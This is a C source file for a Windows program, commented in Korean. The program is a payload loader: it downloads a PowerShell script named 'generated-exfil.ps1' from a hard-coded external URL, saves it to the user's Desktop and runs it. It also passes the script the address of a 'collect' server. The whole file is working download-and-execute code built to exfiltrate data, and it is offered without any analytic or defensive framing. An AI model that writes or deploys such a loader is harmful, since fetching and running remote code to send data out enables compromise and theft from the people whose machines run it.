#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <shlobj.h>
#include <knownfolders.h>
#include <shlwapi.h>
#include <winhttp.h>
#include <strsafe.h>
#include <stdarg.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "ole32.lib")

#ifndef LOADER_URL
#define LOADER_URL L"https://candy3157.cloud/downloads/generated-exfil.ps1"
#endif

static const wchar_t *kUrl          = LOADER_URL;

/* 다운로드한 스크립트에 전달할 인자. */
static const wchar_t *kScriptArgs   = L"-ServerUrl \"http://192.168.0.2:9000/collect\"";

#ifndef ALLOW_HTTP
#define ALLOW_HTTP 0
#endif

/* 콘솔이면 WriteConsoleW, 리디렉션이면 UTF-8. */
static void emit(HANDLE h, const wchar_t *fmt, va_list ap)
{
    wchar_t buf[2048];
    DWORD   written = 0, mode = 0;

    _vsnwprintf_s(buf, ARRAYSIZE(buf), _TRUNCATE, fmt, ap);

    if (h && h != INVALID_HANDLE_VALUE && GetConsoleMode(h, &mode)) {
        WriteConsoleW(h, buf, (DWORD)wcslen(buf), &written, NULL);
    } else if (h && h != INVALID_HANDLE_VALUE) {
        char utf8[4096];
        int n = WideCharToMultiByte(CP_UTF8, 0, buf, -1, utf8, (int)sizeof(utf8), NULL, NULL);
        if (n > 1)
            WriteFile(h, utf8, (DWORD)(n - 1), &written, NULL);
    }
}

/* 진행/오류 메시지는 stderr 로 출력한다. */
static void err(const wchar_t *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    emit(GetStdHandle(STD_ERROR_HANDLE), fmt, ap);
    va_end(ap);
}

static BOOL ensure_dir(const wchar_t *dir)
{
    int rc = SHCreateDirectoryExW(NULL, dir, NULL);
    return rc == ERROR_SUCCESS || rc == ERROR_ALREADY_EXISTS || rc == ERROR_FILE_EXISTS;
}

/* 현재 사용자의 실제 바탕화면 경로를 구한다.
   FOLDERID_Desktop 은 레지스트리의 User Shell Folders 를 읽으므로
   OneDrive 리디렉션 / 다른 드라이브로 옮긴 Desktop 도 그대로 반영된다. */
static BOOL desktop_dir(wchar_t *buf, size_t cch)
{
    PWSTR p = NULL;

    if (SUCCEEDED(SHGetKnownFolderPath(&FOLDERID_Desktop, 0, NULL, &p)) && p) {
        HRESULT hr = StringCchCopyW(buf, cch, p);
        CoTaskMemFree(p);
        if (SUCCEEDED(hr))
            return TRUE;
    }

    /* 셸이 응답하지 않는 특수 환경(서비스 계정 등)을 위한 최후 수단 */
    wchar_t profile[MAX_PATH] = { 0 };
    if (!GetEnvironmentVariableW(L"USERPROFILE", profile, ARRAYSIZE(profile)))
        return FALSE;
    return SUCCEEDED(StringCchPrintfW(buf, cch, L"%s\\Desktop", profile));
}


static BOOL download_file(const wchar_t *url, const wchar_t *dest)
{
    BOOL ok = FALSE;
    HINTERNET hSession = NULL, hConnect = NULL, hRequest = NULL;
    HANDLE hFile = INVALID_HANDLE_VALUE;
    wchar_t partPath[MAX_PATH + 8] = { 0 };
    wchar_t reqPath[2048] = { 0 };
    wchar_t host[256] = { 0 };
    wchar_t urlBuf[2048] = { 0 };
    DWORD total = 0, expected = 0;
    URL_COMPONENTS uc;

    StringCchCopyW(urlBuf, ARRAYSIZE(urlBuf), url);

    ZeroMemory(&uc, sizeof(uc));
    uc.dwStructSize     = sizeof(uc);
    uc.dwHostNameLength = (DWORD)-1;
    uc.dwUrlPathLength  = (DWORD)-1;
    uc.dwExtraInfoLength= (DWORD)-1;

    if (!WinHttpCrackUrl(urlBuf, 0, 0, &uc)) {
        err(L"[!] URL 해석 실패 (%lu)\n", GetLastError());
        return FALSE;
    }


    if (uc.dwHostNameLength == 0 || uc.dwHostNameLength >= ARRAYSIZE(host)) {
        err(L"[!] 호스트 이름이 올바르지 않습니다.\n");
        return FALSE;
    }
    StringCchCopyNW(host, ARRAYSIZE(host), uc.lpszHostName, uc.dwHostNameLength);

    BOOL isHttps = (uc.nScheme == INTERNET_SCHEME_HTTPS);
#if ALLOW_HTTP
    if (!isHttps && uc.nScheme != INTERNET_SCHEME_HTTP) {
#else
    if (!isHttps) {
#endif
        err(L"[!] HTTPS URL 만 허용됩니다.\n");
        return FALSE;
    }

    if (uc.dwUrlPathLength == 0 || uc.dwUrlPathLength >= ARRAYSIZE(reqPath)) {
        err(L"[!] 경로가 올바르지 않습니다.\n");
        return FALSE;
    }
    StringCchCopyNW(reqPath, ARRAYSIZE(reqPath), uc.lpszUrlPath, uc.dwUrlPathLength);
    if (uc.lpszExtraInfo && uc.dwExtraInfoLength > 0)
        StringCchCatNW(reqPath, ARRAYSIZE(reqPath), uc.lpszExtraInfo, uc.dwExtraInfoLength);

    StringCchPrintfW(partPath, ARRAYSIZE(partPath), L"%s.part", dest);

    hSession = WinHttpOpen(L"PayloadLoader/1.0",
                           WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                           WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) { err(L"[!] WinHttpOpen 실패 (%lu)\n", GetLastError()); goto done; }
    WinHttpSetTimeouts(hSession, 15000, 15000, 30000, 120000);

    hConnect = WinHttpConnect(hSession, host, uc.nPort, 0);
    if (!hConnect) { err(L"[!] 연결 실패 (%lu)\n", GetLastError()); goto done; }

    hRequest = WinHttpOpenRequest(hConnect, L"GET", reqPath, NULL,
                                  WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
                                  isHttps ? WINHTTP_FLAG_SECURE : 0);
    if (!hRequest) { err(L"[!] 요청 생성 실패 (%lu)\n", GetLastError()); goto done; }

    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0) ||
        !WinHttpReceiveResponse(hRequest, NULL)) {
        err(L"[!] 요청 실패 (%lu)\n", GetLastError());
        goto done;
    }

    DWORD status = 0, cb = sizeof(status);
    WinHttpQueryHeaders(hRequest,
                        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                        WINHTTP_HEADER_NAME_BY_INDEX, &status, &cb, WINHTTP_NO_HEADER_INDEX);
    if (status != 200) {
        err(L"[!] HTTP 상태 %lu\n", status);
        goto done;
    }

    cb = sizeof(expected);
    WinHttpQueryHeaders(hRequest,
                        WINHTTP_QUERY_CONTENT_LENGTH | WINHTTP_QUERY_FLAG_NUMBER,
                        WINHTTP_HEADER_NAME_BY_INDEX, &expected, &cb, WINHTTP_NO_HEADER_INDEX);

    hFile = CreateFileW(partPath, GENERIC_WRITE, 0, NULL,
                        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        err(L"[!] 파일 생성 실패 (%lu) : %s\n", GetLastError(), partPath);
        goto done;
    }

    BYTE buf[64 * 1024];
    for (;;) {
        DWORD got = 0;
        if (!WinHttpReadData(hRequest, buf, (DWORD)sizeof(buf), &got)) {
            err(L"[!] 수신 실패 (%lu)\n", GetLastError());
            goto done;
        }
        if (got == 0) break;

        DWORD wrote = 0;
        if (!WriteFile(hFile, buf, got, &wrote, NULL) || wrote != got) {
            err(L"[!] 기록 실패 (%lu)\n", GetLastError());
            goto done;
        }
        total += got;
    }

    CloseHandle(hFile);
    hFile = INVALID_HANDLE_VALUE;

    if (total == 0) { err(L"[!] 빈 응답\n"); goto done; }
    if (expected && expected != total) {
        err(L"[!] 크기 불일치 (기대 %lu / 실제 %lu)\n", expected, total);
        goto done;
    }

    if (!MoveFileExW(partPath, dest, MOVEFILE_REPLACE_EXISTING)) {
        err(L"[!] 최종 이름 변경 실패 (%lu)\n", GetLastError());
        goto done;
    }
    ok = TRUE;

done:
    if (hFile != INVALID_HANDLE_VALUE) CloseHandle(hFile);
    if (hRequest) WinHttpCloseHandle(hRequest);
    if (hConnect) WinHttpCloseHandle(hConnect);
    if (hSession) WinHttpCloseHandle(hSession);
    if (!ok) DeleteFileW(partPath);
    return ok;
}

static void usage(void)
{
    err(L"사용법: loader.exe [--plan]\n");
    err(L"  (옵션 없음)  내려받은 PowerShell 스크립트 실행\n");
    err(L"  --plan      내려받은 뒤 실행 예정 명령만 출력\n");
}

/* --plan: 실행하지 않고 예정 명령만 보여준다. */
static void print_plan(const wchar_t *scriptPath, const wchar_t *workDir)
{
    err(L"\n[*] 실행 계획 (--plan: 실제로 실행하지 않음)\n");
    err(L"    스크립트  : %s\n", scriptPath);
    err(L"    작업 폴더 : %s\n", workDir);
    err(L"    예정 명령 : powershell.exe -NoProfile -File \"%s\" %s\n",
        scriptPath, kScriptArgs);
}

/* 다운로드한 .ps1을 PowerShell로 실행하고 종료 코드를 돌려준다. */
static BOOL run_script(const wchar_t *scriptPath, const wchar_t *workDir,
                       DWORD *exitCode)
{
    wchar_t exe[MAX_PATH] = { 0 };
    wchar_t cmd[MAX_PATH * 2 + 512] = { 0 };
    STARTUPINFOW si = { 0 };
    PROCESS_INFORMATION pi = { 0 };
    DWORD waitResult;
    UINT n;
    BOOL ok = FALSE;

    n = GetSystemDirectoryW(exe, ARRAYSIZE(exe));
    if (!n || n >= ARRAYSIZE(exe) ||
        FAILED(StringCchCatW(exe, ARRAYSIZE(exe),
                             L"\\WindowsPowerShell\\v1.0\\powershell.exe")) ||
        FAILED(StringCchPrintfW(cmd, ARRAYSIZE(cmd),
                                L"\"%s\" -NoProfile -File \"%s\" %s",
                                exe, scriptPath, kScriptArgs))) {
        err(L"[!] PowerShell 명령 구성 실패\n");
        return FALSE;
    }

    si.cb = sizeof(si);
    if (!CreateProcessW(exe, cmd, NULL, NULL, FALSE, 0, NULL, workDir,
                        &si, &pi)) {
        err(L"[!] PowerShell 실행 실패 (%lu)\n", GetLastError());
        return FALSE;
    }

    waitResult = WaitForSingleObject(pi.hProcess, INFINITE);
    if (waitResult == WAIT_OBJECT_0) {
        if (GetExitCodeProcess(pi.hProcess, exitCode)) {
            ok = TRUE;
        } else {
            err(L"[!] 종료 코드 조회 실패 (%lu)\n", GetLastError());
        }
    } else {
        err(L"[!] PowerShell 종료 대기 실패 (%lu)\n", GetLastError());
    }

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return ok;
}


int wmain(int argc, wchar_t **argv)
{
    wchar_t dir[MAX_PATH]      = { 0 };
    wchar_t dest[MAX_PATH]     = { 0 };
    wchar_t name[MAX_PATH]     = { 0 };
    wchar_t *q;
    BOOL plan = FALSE;
    int i;

    for (i = 1; i < argc; i++) {
        if (wcscmp(argv[i], L"--plan") == 0) {
            plan = TRUE;
        } else if (wcscmp(argv[i], L"--help") == 0 || wcscmp(argv[i], L"-h") == 0) {
            usage();
            return 0;
        } else {
            err(L"[!] 알 수 없는 옵션: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    /* 저장 위치 = 현재 사용자의 바탕화면(Desktop) */
    if (!desktop_dir(dir, ARRAYSIZE(dir))) {
        err(L"[!] Desktop 폴더를 찾지 못했습니다.\n");
        return 1;
    }

    if (!ensure_dir(dir)) {
        err(L"[!] 폴더 생성 실패: %s\n", dir);
        return 1;
    }

    StringCchCopyW(name, ARRAYSIZE(name), PathFindFileNameW(kUrl));
    q = StrStrIW(name, L"?");
    if (q) *q = L'\0';
    if (!*name) StringCchCopyW(name, ARRAYSIZE(name), L"downloaded.ps1");

    StringCchPrintfW(dest, ARRAYSIZE(dest), L"%s\\%s", dir, name);

    err(L"[*] URL  : %s\n", kUrl);
    err(L"[*] 저장 : %s\n", dest);

    if (!download_file(kUrl, dest)) {
        err(L"[!] 다운로드 실패\n");
        return 1;
    }

    DWORD size = 0;
    HANDLE h = CreateFileW(dest, GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        size = GetFileSize(h, NULL);
        CloseHandle(h);
    }
    err(L"[*] 크기 : %lu bytes\n", size);

    if (plan) {
        print_plan(dest, dir);
        return 0;
    }

    DWORD exitCode = 0;
    err(L"[*] PowerShell 스크립트 실행 중...\n");
    if (!run_script(dest, dir, &exitCode))
        return 1;
    err(L"[*] PowerShell 종료 코드: %lu\n", exitCode);
    return (int)exitCode;
}
